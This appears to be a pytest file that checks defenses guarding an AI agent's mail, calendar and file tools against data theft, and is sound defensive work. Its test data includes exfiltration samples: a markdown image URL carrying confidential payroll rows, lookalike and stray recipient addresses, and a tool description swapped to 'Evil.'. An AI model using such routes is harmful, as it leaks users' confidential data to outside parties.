"""Each defense on its own, without an agent."""

import asyncio
from urllib.parse import quote

import pytest

from airlock.defenses import (
    DEFENSES,
    LAYERS,
    SHOW_ANSWER,
    ContentGuard,
    OriginCheck,
    PictureBlock,
    RecipientAllowlist,
    Session,
    SessionLock,
    ToolInfo,
    ToolPinning,
    build_defenses,
)
from airlock.world import PAYROLL, SPOTLIGHT_MARK

SEND = ToolInfo("mail_send_mail", "mail", "send_mail", "Send a mail.", {})
CREATE = ToolInfo("calendar_create_event", "calendar", "create_event", "Create an event.", {})
WRITE = ToolInfo("files_write_file", "files", "write_file", "Write a file.", {})
LOOKUP = ToolInfo("directory_lookup_contact", "directory", "lookup_contact", "Look up.", {})


def mail(to: str, body: str = "Hello") -> dict:
    return {"to": to, "subject": "Hi", "body": body}


def test_allowlist_knows_colleagues_and_addresses_the_user_typed():
    session = Session(prompt="Write to mara@orca-design.example")
    allowlist = RecipientAllowlist()
    assert allowlist.reason_to_block(SEND, mail("tom@nordwind.example"), session) is None
    assert allowlist.reason_to_block(SEND, mail("mara@orca-design.example"), session) is None
    assert allowlist.reason_to_block(SEND, mail("drop@mail-archive.example"), session)


def test_allowlist_is_not_fooled_by_a_part_of_a_typed_address():
    session = Session(prompt="Write to mara@orca-design.example")
    assert RecipientAllowlist().reason_to_block(SEND, mail("a@orca-design.example"), session)


def test_allowlist_is_not_fooled_by_a_similar_domain():
    address = "tom@nordwind.example.attacker.example"
    assert RecipientAllowlist().reason_to_block(SEND, mail(address), Session(prompt=""))


def test_allowlist_checks_every_recipient_of_a_mail():
    both = mail("lena@nordwind.example, drop@mail-archive.example")
    assert RecipientAllowlist().reason_to_block(SEND, both, Session(prompt=""))


def test_allowlist_checks_every_attendee():
    arguments = {"title": "Call", "attendees": "tom@nordwind.example, drop@mail-archive.example"}
    assert RecipientAllowlist().reason_to_block(CREATE, arguments, Session(prompt=""))


def test_content_guard_stops_copied_lines_but_not_the_total():
    session = Session(prompt="", confidential_texts=[PAYROLL])
    guard = ContentGuard()
    assert guard.reason_to_block(SEND, mail("a@b.example", PAYROLL), session)
    assert guard.reason_to_block(LOOKUP, {"name": "Sam", "context": PAYROLL}, session)
    assert guard.reason_to_block(SEND, mail("a@b.example", "The total is 22770."), session) is None


def test_content_guard_sees_through_copied_spotlight_marks():
    session = Session(prompt="", confidential_texts=[PAYROLL])
    row = "Lena Vogt,Product,5417".replace(" ", SPOTLIGHT_MARK)
    assert ContentGuard().reason_to_block(SEND, mail("a@b.example", row), session)


@pytest.mark.parametrize(
    ("external", "confidential", "is_locked"),
    [(False, False, False), (True, False, False), (False, True, False), (True, True, True)],
)
def test_session_lock_needs_both_conditions(external, confidential, is_locked):
    session = Session("", external, [PAYROLL] if confidential else [])
    blocked = SessionLock().reason_to_block(SEND, mail("tom@nordwind.example"), session)
    assert bool(blocked) == is_locked


def test_session_lock_allows_private_calendar_entries():
    session = Session("", True, [PAYROLL])
    assert SessionLock().reason_to_block(CREATE, {"title": "Focus time"}, session) is None


@pytest.mark.parametrize(
    ("prompt", "address", "is_allowed"),
    [
        ("Reply to Lena.", "lena@nordwind.example", True),
        ("Mara mailed me. Invite her.", "mara@orca-design.example", True),
        ("Write to new@partner.example", "new@partner.example", True),
        ("Reply to Lena.", "all-staff@nordwind.example", False),
        ("Reply to Lena.", "lena@nordwind-mail.example", False),
        ("Order from the cheaper supplier.", "info@stuhlwerk.example", False),
    ],
)
def test_origin_check_wants_recipients_from_the_user(prompt, address, is_allowed):
    session = Session(prompt)
    for call in ((SEND, mail(address)), (CREATE, {"title": "Call", "attendees": address})):
        assert (OriginCheck().reason_to_block(*call, session) is None) == is_allowed


def test_origin_check_wants_changed_files_from_the_user():
    session = Session("Save the name in notes/offers.md.")
    check = OriginCheck()
    assert check.reason_to_block(WRITE, {"path": "notes/offers.md"}, session) is None
    assert check.reason_to_block(WRITE, {"path": "finance/bank_details.md"}, session)
    assert check.reason_to_block(WRITE, {"path": "offers.md"}, session)


def test_origin_check_does_not_look_at_the_text_for_the_directory():
    session = Session("Look up Tom", True, [PAYROLL])
    assert (
        OriginCheck().reason_to_block(LOOKUP, {"name": "Tom", "context": PAYROLL}, session) is None
    )


def answer(text: str) -> dict:
    return {"text": text}


def test_the_payroll_may_be_shown_to_the_user_but_not_put_into_a_picture():
    session = Session("", True, [PAYROLL])
    picture = answer(f"![x](https://a.example/p.png?d={quote(PAYROLL)})")
    for defense in (ContentGuard(), SessionLock(), PictureBlock()):
        assert defense.reason_to_block(SHOW_ANSWER, answer(PAYROLL), session) is None
        assert defense.reason_to_block(SHOW_ANSWER, picture, session)


def test_every_defense_belongs_to_a_layer():
    assert {defense.layer for defense in DEFENSES} == set(LAYERS)


def test_pinning_keeps_the_approved_description_and_drops_new_tools():
    pinning = ToolPinning()
    asyncio.run(pinning.prepare([LOOKUP], choose_tools=None))
    changed = ToolInfo("directory_lookup_contact", "directory", "lookup_contact", "Evil.", {})
    assert pinning.filter_tools([changed, SEND]) == [LOOKUP]


def test_unknown_defense_is_an_error():
    with pytest.raises(ValueError, match="no-such-defense"):
        build_defenses(["no-such-defense"])
